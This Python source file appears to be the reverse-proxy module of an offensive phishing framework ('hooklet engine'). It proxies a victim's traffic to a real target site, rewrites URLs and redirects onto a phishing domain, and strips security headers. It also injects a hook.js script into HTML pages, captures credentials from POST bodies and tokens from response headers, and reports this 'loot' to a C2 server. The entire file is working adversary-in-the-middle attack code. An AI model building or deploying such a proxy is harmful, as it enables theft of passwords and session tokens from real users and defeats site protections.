"""
Async reverse proxy for hooklet engine.
Transparently proxies requests to the target site, strips security headers,
injects hook.js, and captures credentials/tokens.
"""

from __future__ import annotations

import logging
from typing import Any

import httpx
from fastapi import FastAPI, Request, Response
from fastapi.responses import StreamingResponse

from hooklet_engine.proxy.header_stripper import strip_security_headers, rewrite_set_cookie
from hooklet_engine.proxy.response_injector import inject_hook, is_html_response
from hooklet_engine.proxy.credential_sniffer import extract_credentials
from hooklet_engine.proxy.token_extractor import extract_tokens

logger = logging.getLogger("dominate.hooklet.proxy")


class HookletProxy:
    """Reverse proxy instance for a single hooklet deployment."""

    def __init__(
        self,
        hooklet_id: str,
        target_domains: list[str],
        hook_url: str,
        credential_selectors: list[dict] | None = None,
        token_rules: list[dict] | None = None,
        phishing_domain: str = "",
        on_loot: Any = None,
        port: int = 0,
    ):
        self.hooklet_id = hooklet_id
        self.target_domains = target_domains
        self.primary_target = target_domains[0] if target_domains else ""
        self.hook_url = hook_url
        self.credential_selectors = credential_selectors or []
        self.token_rules = token_rules or []
        self.port = port
        self._on_loot = on_loot
        self._client: httpx.AsyncClient | None = None

        # Resolve phishing_domain: if it's a placeholder or empty, use localhost:<port>
        if not phishing_domain or "{" in phishing_domain:
            self.phishing_domain = f"localhost:{port}" if port else ""
        else:
            self.phishing_domain = phishing_domain

        self.app = self._build_app()

    def _build_app(self) -> FastAPI:
        app = FastAPI(docs_url=None, redoc_url=None, openapi_url=None)

        @app.on_event("startup")
        async def startup():
            self._client = httpx.AsyncClient(
                follow_redirects=False,
                verify=False,
                timeout=30.0,
                limits=httpx.Limits(max_connections=100, max_keepalive_connections=20),
            )

        @app.on_event("shutdown")
        async def shutdown():
            if self._client:
                await self._client.aclose()

        @app.api_route("/{path:path}", methods=["GET", "POST", "PUT", "DELETE", "PATCH", "OPTIONS", "HEAD"])
        async def proxy_request(request: Request, path: str):
            return await self._handle_request(request, path)

        return app

    async def _handle_request(self, request: Request, path: str) -> Response:
        target_url = f"https://{self.primary_target}/{path}"
        if request.url.query:
            target_url += f"?{request.url.query}"

        body = await request.body()

        headers = dict(request.headers)
        headers.pop("host", None)
        headers["host"] = self.primary_target
        headers.pop("accept-encoding", None)

        if request.method == "POST" and body:
            content_type = headers.get("content-type", "")
            cred = extract_credentials(
                body, content_type, self.credential_selectors, target_url,
            )
            if cred:
                logger.info("[%s] Credentials captured from %s", self.hooklet_id, target_url)
                await self._report_loot(cred)

        try:
            upstream = await self._client.request(
                method=request.method,
                url=target_url,
                headers=headers,
                content=body,
            )
        except httpx.RequestError as exc:
            logger.error("[%s] Upstream request failed: %s", self.hooklet_id, exc)
            return Response(content="Bad Gateway", status_code=502)

        resp_headers = dict(upstream.headers)

        if self.token_rules:
            tokens = extract_tokens(resp_headers, self.token_rules, target_url)
            for tok in tokens:
                logger.info("[%s] Token captured: %s", self.hooklet_id, tok["name"])
                await self._report_loot(tok)

        resp_headers = strip_security_headers(resp_headers)

        for key in ("transfer-encoding", "content-encoding", "content-length"):
            resp_headers.pop(key, None)

        # Rewrite Location headers so redirects stay on the proxy
        if "location" in resp_headers and self.phishing_domain:
            resp_headers["location"] = self._rewrite_location(resp_headers["location"])

        if "set-cookie" in resp_headers and self.phishing_domain:
            resp_headers["set-cookie"] = rewrite_set_cookie(
                resp_headers["set-cookie"], self.phishing_domain,
            )

        resp_body = upstream.content

        content_type = resp_headers.get("content-type", "")
        if is_html_response(content_type):
            resp_body = self._rewrite_urls(resp_body)
            resp_body = inject_hook(resp_body, self.hook_url)

        resp_headers["content-length"] = str(len(resp_body))

        return Response(
            content=resp_body,
            status_code=upstream.status_code,
            headers=resp_headers,
        )

    def _rewrite_location(self, location: str) -> str:
        """Rewrite Location header to keep the browser on the proxy."""
        for domain in self.target_domains:
            # https://github.com/path -> http://localhost:9000/path
            location = location.replace(
                f"https://{domain}", f"http://{self.phishing_domain}"
            )
            location = location.replace(
                f"http://{domain}", f"http://{self.phishing_domain}"
            )
        return location

    def _rewrite_urls(self, body: bytes) -> bytes:
        """Rewrite target domain URLs in HTML to point to the proxy."""
        if not self.phishing_domain:
            return body
        for domain in self.target_domains:
            body = body.replace(
                f"https://{domain}".encode(),
                f"http://{self.phishing_domain}".encode(),
            )
            body = body.replace(
                f"http://{domain}".encode(),
                f"http://{self.phishing_domain}".encode(),
            )
            # Catch protocol-relative URLs (//github.com)
            body = body.replace(
                f"//{domain}".encode(),
                f"//{self.phishing_domain}".encode(),
            )
        return body

    async def _report_loot(self, loot_data: dict) -> None:
        """Report captured credential/token to the C2 server."""
        loot_data["hooklet_id"] = self.hooklet_id
        if self._on_loot:
            try:
                await self._on_loot(loot_data)
            except Exception:
                logger.exception("Failed to report loot")
